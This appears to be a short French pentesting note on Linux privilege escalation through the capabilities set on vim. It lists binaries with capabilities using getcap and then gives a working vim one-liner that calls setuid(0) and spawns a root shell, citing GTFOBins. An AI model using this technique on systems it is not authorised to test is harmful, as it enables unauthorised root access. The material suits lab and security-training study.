---
icon: spinner
---

# Capacités (Vim) - Élévation de privilèges Linux

Si nous filtrons par les capacités, vim apparaît :

```bash
getcap -r / 2>/dev/null
```

Nous utilisons le site web [gtfobins](https://gtfobins.github.io/#+capabilities) pour obtenir de l'aide.

<figure><img src="../../.gitbook/assets/Pasted image 20231126000958.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/Pasted image 20231126001048.png" alt=""><figcaption></figcaption></figure>

```bash
vim -c ':py import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'
```

<figure><img src="../../.gitbook/assets/Pasted image 20231126001206.png" alt=""><figcaption></figcaption></figure>
